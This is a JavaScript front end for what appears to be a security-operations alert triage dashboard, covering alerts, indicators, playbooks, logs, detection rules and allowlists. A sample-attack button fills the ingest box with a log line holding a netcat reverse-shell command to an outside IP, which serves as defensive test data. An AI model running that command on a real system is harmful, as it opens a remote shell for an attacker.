const state = {
  alerts: [],
  selectedAlertUid: null,
  rules: [],
  allowlists: [],
};

async function api(url, opts = {}) {
  const res = await fetch(url, {
    headers: { "Content-Type": "application/json" },
    ...opts,
  });
  if (!res.ok) {
    const err = await res.json().catch(() => ({ error: res.statusText }));
    throw new Error(err.error || "Request failed");
  }
  return res.json();
}

function esc(val) {
  return String(val ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function showToast(msg) {
  const t = document.getElementById("toast");
  t.textContent = msg;
  t.classList.remove("hidden");
  clearTimeout(t._timer);
  t._timer = setTimeout(() => t.classList.add("hidden"), 3000);
}

function switchTab(tabName) {
  document.querySelectorAll(".tab-btn").forEach((b) => b.classList.toggle("active", b.dataset.tab === tabName));
  document.querySelectorAll(".tab-panel").forEach((p) => p.classList.toggle("active", p.id === `tab-${tabName}`));
}

function renderBarChart(containerId, dataMap, colorMap = {}) {
  const el = document.getElementById(containerId);
  const entries = Object.entries(dataMap || {});
  if (!entries.length) {
    el.innerHTML = '<div class="muted">No data yet.</div>';
    return;
  }
  const max = Math.max(1, ...entries.map(([, v]) => v));
  el.innerHTML = entries
    .map(([k, v]) => {
      const pct = Math.round((v / max) * 100);
      const color = colorMap[k] || "var(--primary)";
      return `
        <div class="bar-row">
          <span>${esc(k)}</span>
          <div class="bar-track"><div class="bar-fill" style="width:${pct}%;background:${color}"></div></div>
          <strong>${v}</strong>
        </div>`;
    })
    .join("");
}

async function loadOverview() {
  const [metrics, auditRes] = await Promise.all([api("/api/metrics"), api("/api/audit")]);
  document.getElementById("kpi-events").textContent = metrics.total_events;
  document.getElementById("kpi-alerts").textContent = metrics.active_alerts;
  document.getElementById("kpi-open").textContent = `${metrics.open_alerts} open in queue`;
  document.getElementById("nav-open-count").textContent = metrics.open_alerts;
  document.getElementById("kpi-crit-high").textContent =
    (metrics.by_severity.critical || 0) + (metrics.by_severity.high || 0);
  document.getElementById("kpi-tuning").textContent = `${metrics.tuning_reduction_pct}%`;
  document.getElementById("kpi-suppressed").textContent = `${metrics.suppressed_alerts} alerts suppressed`;
  document.getElementById("kpi-escalated").textContent = metrics.escalated_alerts;

  renderBarChart("chart-severity", metrics.by_severity, {
    critical: "var(--critical)",
    high: "var(--high)",
    medium: "var(--medium)",
    low: "var(--low)",
  });
  renderBarChart("chart-tactics", metrics.by_tactic);
  renderBarChart("chart-sources", metrics.by_source);

  const feed = document.getElementById("audit-feed");
  feed.innerHTML = (auditRes.audit || [])
    .slice(0, 12)
    .map(
      (a) => `
      <div class="audit-item">
        <strong>${esc(a.action)}</strong> on <code>${esc(a.target)}</code> by ${esc(a.actor)}
        <div class="muted">${esc(a.details)} • ${esc(a.timestamp.slice(0, 19).replace("T", " "))}</div>
      </div>`
    )
    .join("") || '<div class="muted">No audit events recorded.</div>';
}

async function loadAlerts() {
  const res = await api("/api/alerts");
  state.alerts = res.alerts || [];
  renderAlertTable();
  if (state.selectedAlertUid) {
    const stillExists = state.alerts.find((a) => a.alert_uid === state.selectedAlertUid);
    if (stillExists) renderAlertDetail(stillExists);
    else if (state.alerts.length) selectAlert(state.alerts[0].alert_uid);
    else document.getElementById("alert-detail-pane").innerHTML = '<div class="empty-state">All alerts suppressed or resolved.</div>';
  } else if (state.alerts.length) {
    selectAlert(state.alerts[0].alert_uid);
  }
}

function renderAlertTable() {
  const q = document.getElementById("filter-search").value.toLowerCase();
  const sev = document.getElementById("filter-severity").value;
  const st = document.getElementById("filter-status").value;

  const filtered = state.alerts.filter((a) => {
    if (sev && a.severity !== sev) return false;
    if (st && a.status !== st) return false;
    if (q) {
      const hay = `${a.alert_uid} ${a.rule_id} ${a.title} ${a.host} ${a.src_ip} ${a.user} ${a.mitre_technique_id} ${a.mitre_tactic}`.toLowerCase();
      if (!hay.includes(q)) return false;
    }
    return true;
  });

  const tbody = document.getElementById("alert-tbody");
  tbody.innerHTML = filtered
    .map(
      (a) => `
      <tr class="alert-row ${a.alert_uid === state.selectedAlertUid ? "selected" : ""}" data-uid="${esc(a.alert_uid)}">
        <td><strong>${esc(a.alert_uid)}</strong><div class="muted">${esc(a.rule_id)}</div></td>
        <td><span class="badge sev-${esc(a.severity)}">${esc(a.severity)}</span></td>
        <td>
          <strong>${esc(a.title)}</strong>
          <div class="muted">${esc(a.mitre_tactic)} (${esc(a.mitre_technique_id)})</div>
        </td>
        <td><code>${esc(a.host)}</code><div class="muted">${esc(a.src_ip || a.user || "-")}</div></td>
        <td>${esc(a.status)}<div class="muted">${esc(a.verdict)}</div></td>
      </tr>`
    )
    .join("") || '<tr><td colspan="5" class="muted">No matching alerts.</td></tr>';

  tbody.querySelectorAll(".alert-row").forEach((row) => {
    row.addEventListener("click", () => selectAlert(row.dataset.uid));
  });
}

function selectAlert(uid) {
  state.selectedAlertUid = uid;
  renderAlertTable();
  const alert = state.alerts.find((a) => a.alert_uid === uid);
  if (alert) renderAlertDetail(alert);
}

function renderAlertDetail(a) {
  const enr = a.enrichment || {};
  const decodedHtml = (enr.decoded_powershell || []).length
    ? `<div class="section-box">
         <h4>Decoded PowerShell (-EncodedCommand)</h4>
         <pre class="code-block">${esc(enr.decoded_powershell.join("\n"))}</pre>
       </div>`
    : "";

  const fpHintsHtml = (enr.fp_hints || []).length
    ? `<div class="section-box" style="border-color: var(--medium)">
         <h4>False-Positive / Asset Context Hint</h4>
         ${enr.fp_hints.map((h) => `<div>• ${esc(h)}</div>`).join("")}
       </div>`
    : "";

  const iocsHtml = [
    ...(enr.ips || []).map(
      (ip) => `<div class="ioc-row"><span>IP: <code>${esc(ip.indicator)}</code> — ${esc(ip.category || "")}</span><span class="badge rep-${esc(ip.reputation)}">${esc(ip.reputation)}</span></div>`
    ),
    ...(enr.domains || []).map(
      (d) => `<div class="ioc-row"><span>Domain: <code>${esc(d.indicator)}</code> — ${esc(d.category || "")}</span><span class="badge rep-${esc(d.reputation)}">${esc(d.reputation)}</span></div>`
    ),
    ...(enr.hashes || []).map(
      (h) => `<div class="ioc-row"><span>Hash: <code>${esc(h.indicator.slice(0, 20))}...</code> — ${esc(h.malware_family || "")} (${esc(h.vt_detections || "")})</span><span class="badge rep-${esc(h.reputation)}">${esc(h.reputation)}</span></div>`
    ),
  ].join("");

  const checklistHtml = (a.triage_steps || [])
    .map((step, i) => {
      const checked = a.checklist && a.checklist[i] ? "checked" : "";
      return `<label class="checklist-item"><input type="checkbox" class="chk-step" data-idx="${i}" ${checked} /><span>${esc(step)}</span></label>`;
    })
    .join("");

  const evidenceText = (a.evidence || []).map((ev) => ev.raw_log || JSON.stringify(ev)).join("\n");

  const pane = document.getElementById("alert-detail-pane");
  pane.innerHTML = `
    <div class="detail-header">
      <div>
        <span class="badge sev-${esc(a.severity)}">${esc(a.severity)}</span>
        <span class="badge rep-unknown">${esc(a.mitre_technique_id)} • ${esc(a.mitre_tactic)}</span>
        <h3 style="margin:8px 0 4px">${esc(a.alert_uid)}: ${esc(a.title)}</h3>
        <div class="muted">Host: <code>${esc(a.host)}</code> • User: <code>${esc(a.user || "N/A")}</code> • Src IP: <code>${esc(a.src_ip || "N/A")}</code> • Risk Score: <strong>${enr.risk_score ?? 0}/100</strong></div>
      </div>
      <a class="btn btn-secondary" href="/api/alerts/${esc(a.alert_uid)}/report" target="_blank">Export Report (.md)</a>
    </div>

    <div class="section-box">
      <h4>SOAR Automated Assessment</h4>
      <p style="margin:0 0 6px">${esc(a.description)}</p>
      <strong>Recommendation:</strong> ${esc(enr.recommendation || "")}
    </div>

    ${fpHintsHtml}
    ${decodedHtml}

    <div class="section-box">
      <h4>Enriched Indicators of Compromise (IOCs)</h4>
      <div class="ioc-list">${iocsHtml || '<div class="muted">No IOCs extracted.</div>'}</div>
    </div>

    <div class="section-box">
      <h4>Guided L1 Triage Playbook</h4>
      ${checklistHtml}
    </div>

    <div class="section-box">
      <h4>Analyst Triage &amp; Verdict</h4>
      <div class="form-row" style="margin-bottom:8px">
        <select id="triage-status">
          ${["New", "Investigating", "Escalated to L2", "Closed - True Positive", "Closed - False Positive"]
            .map((s) => `<option value="${s}" ${a.status === s ? "selected" : ""}>${s}</option>`)
            .join("")}
        </select>
        <select id="triage-verdict">
          ${["Pending", "True Positive", "False Positive"]
            .map((v) => `<option value="${v}" ${a.verdict === v ? "selected" : ""}>${v}</option>`)
            .join("")}
        </select>
      </div>
      <textarea id="triage-notes" rows="3" style="width:100%;margin-bottom:8px" placeholder="Document L1 investigation findings, IOC checks, and containment/escalation rationale...">${esc(a.analyst_notes)}</textarea>
      <div style="display:flex;gap:8px;flex-wrap:wrap">
        <button id="btn-save-triage" class="btn btn-primary">Save Investigation</button>
        <button id="btn-escalate-l2" class="btn btn-danger">Escalate to L2 (TP)</button>
        <button id="btn-close-fp" class="btn btn-success">Close as False Positive</button>
      </div>
    </div>

    <div class="section-box">
      <h4>Raw Log Evidence (${a.event_count} event${a.event_count === 1 ? "" : "s"})</h4>
      <pre class="code-block">${esc(evidenceText)}</pre>
    </div>
  `;

  async function saveUpdate(override = {}) {
    const checklist = Array.from(pane.querySelectorAll(".chk-step")).map((c) => c.checked);
    const payload = {
      status: override.status || document.getElementById("triage-status").value,
      verdict: override.verdict || document.getElementById("triage-verdict").value,
      analyst_notes: document.getElementById("triage-notes").value,
      checklist,
    };
    await api(`/api/alerts/${a.alert_uid}`, { method: "PATCH", body: JSON.stringify(payload) });
    showToast(`Updated ${a.alert_uid}`);
    await Promise.all([loadAlerts(), loadOverview()]);
  }

  document.getElementById("btn-save-triage").onclick = () => saveUpdate();
  document.getElementById("btn-escalate-l2").onclick = () =>
    saveUpdate({ status: "Escalated to L2", verdict: "True Positive" });
  document.getElementById("btn-close-fp").onclick = () =>
    saveUpdate({ status: "Closed - False Positive", verdict: "False Positive" });
}

async function loadLogs() {
  const search = document.getElementById("log-search").value;
  const logsource = document.getElementById("log-source-filter").value;
  const params = new URLSearchParams({ limit: "200", search, logsource });
  const res = await api(`/api/events?${params.toString()}`);
  const tbody = document.getElementById("logs-tbody");
  tbody.innerHTML = (res.events || [])
    .map(
      (ev) => `
      <tr>
        <td>${esc((ev.timestamp || "").slice(0, 19).replace("T", " "))}</td>
        <td>${esc(ev.logsource)}</td>
        <td>${esc(ev.event_type)}</td>
        <td>${esc(ev.host || "-")}</td>
        <td>${esc(ev.src_ip || "-")}</td>
        <td>${esc(ev.user || ev.recipient || "-")}</td>
        <td>${esc((ev.raw_log || "").slice(0, 140))}</td>
      </tr>`
    )
    .join("") || '<tr><td colspan="7" class="muted">No matching events found.</td></tr>';
}

async function loadRulesAndTuning() {
  const [rulesRes, alRes] = await Promise.all([api("/api/rules"), api("/api/allowlists")]);
  state.rules = rulesRes.rules || [];
  state.allowlists = alRes.allowlists || [];

  document.getElementById("rules-count").textContent = state.rules.length;
  const select = document.getElementById("al-rule-id");
  select.innerHTML = '<option value="*">Any Rule (*)</option>' +
    state.rules.map((r) => `<option value="${esc(r.id)}">${esc(r.id)} — ${esc(r.title)}</option>`).join("");

  document.getElementById("rules-container").innerHTML = state.rules
    .map(
      (r) => `
      <div class="rule-card">
        <div class="rule-top">
          <strong>${esc(r.id)}: ${esc(r.title)}</strong>
          <span class="badge sev-${esc(r.severity)}">${esc(r.severity)}</span>
        </div>
        <div class="muted">${esc(r.mitre.tactic)} • <code>${esc(r.mitre.technique_id)}</code> • Source: <code>${esc(r.logsource)}</code></div>
        <p style="margin:6px 0 0;font-size:0.83rem">${esc(r.description)}</p>
      </div>`
    )
    .join("");

  document.getElementById("allowlists-container").innerHTML = state.allowlists
    .map(
      (al) => `
      <div class="al-card">
        <div class="al-top">
          <div>
            <strong>${esc(al.id)}: ${esc(al.name)}</strong>
            <div class="muted">Rule: <code>${esc(al.rule_id)}</code> | Match: <code>${esc(al.field)} == ${esc(al.value)}</code></div>
          </div>
          <button class="btn ${al.enabled ? "btn-success" : "btn-secondary"} btn-toggle-al" data-id="${esc(al.id)}" data-enabled="${!al.enabled}">
            ${al.enabled ? "Enabled" : "Disabled"}
          </button>
        </div>
        <div class="muted">${esc(al.reason)}</div>
      </div>`
    )
    .join("");

  document.querySelectorAll(".btn-toggle-al").forEach((btn) => {
    btn.addEventListener("click", async () => {
      const enabled = btn.dataset.enabled === "true";
      const res = await api(`/api/allowlists/${btn.dataset.id}/toggle`, {
        method: "POST",
        body: JSON.stringify({ enabled }),
      });
      showToast(`Allowlist ${btn.dataset.id} ${enabled ? "enabled" : "disabled"} (${res.sync.suppressed} suppressed)`);
      await Promise.all([loadRulesAndTuning(), loadAlerts(), loadOverview()]);
    });
  });
}

function init() {
  document.querySelectorAll(".tab-btn").forEach((btn) => {
    btn.addEventListener("click", () => {
      switchTab(btn.dataset.tab);
      if (btn.dataset.tab === "logs") loadLogs();
      if (btn.dataset.tab === "rules") loadRulesAndTuning();
    });
  });

  ["filter-search", "filter-severity", "filter-status"].forEach((id) => {
    document.getElementById(id).addEventListener("input", renderAlertTable);
    document.getElementById(id).addEventListener("change", renderAlertTable);
  });

  document.getElementById("btn-search-logs").addEventListener("click", loadLogs);
  document.getElementById("log-search").addEventListener("keydown", (e) => {
    if (e.key === "Enter") loadLogs();
  });

  document.getElementById("btn-sample-attack").addEventListener("click", () => {
    const now = new Date().toISOString();
    document.getElementById("ingest-textarea").value =
      `${now} WEB-PROD-01 auditd[9991]: USER=www-data SRC=45.155.205.91 CMD=bash -c "nc -e /bin/sh 45.155.205.91 9001"`;
  });

  document.getElementById("btn-ingest").addEventListener("click", async () => {
    const raw_logs = document.getElementById("ingest-textarea").value;
    if (!raw_logs.trim()) return;
    const res = await api("/api/ingest", { method: "POST", body: JSON.stringify({ raw_logs }) });
    showToast(`Ingested ${res.ingested_events} event(s); ${res.inserted} new alert(s) triggered.`);
    document.getElementById("ingest-textarea").value = "";
    await Promise.all([loadLogs(), loadAlerts(), loadOverview()]);
  });

  document.getElementById("allowlist-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    const payload = {
      name: document.getElementById("al-name").value,
      rule_id: document.getElementById("al-rule-id").value,
      field: document.getElementById("al-field").value,
      value: document.getElementById("al-value").value,
      reason: document.getElementById("al-reason").value,
    };
    await api("/api/allowlists", { method: "POST", body: JSON.stringify(payload) });
    e.target.reset();
    showToast("Custom tuning rule added & alerts re-evaluated.");
    await Promise.all([loadRulesAndTuning(), loadAlerts(), loadOverview()]);
  });

  document.getElementById("btn-simulate").addEventListener("click", async () => {
    const res = await api("/api/simulate", { method: "POST", body: JSON.stringify({ reset: true }) });
    showToast(`Simulation complete: ${res.ingested_events} events, ${res.active} active alerts.`);
    state.selectedAlertUid = null;
    await Promise.all([loadOverview(), loadAlerts(), loadLogs(), loadRulesAndTuning()]);
  });

  Promise.all([loadOverview(), loadAlerts(), loadRulesAndTuning()]).catch((err) => showToast(err.message));
}

init();
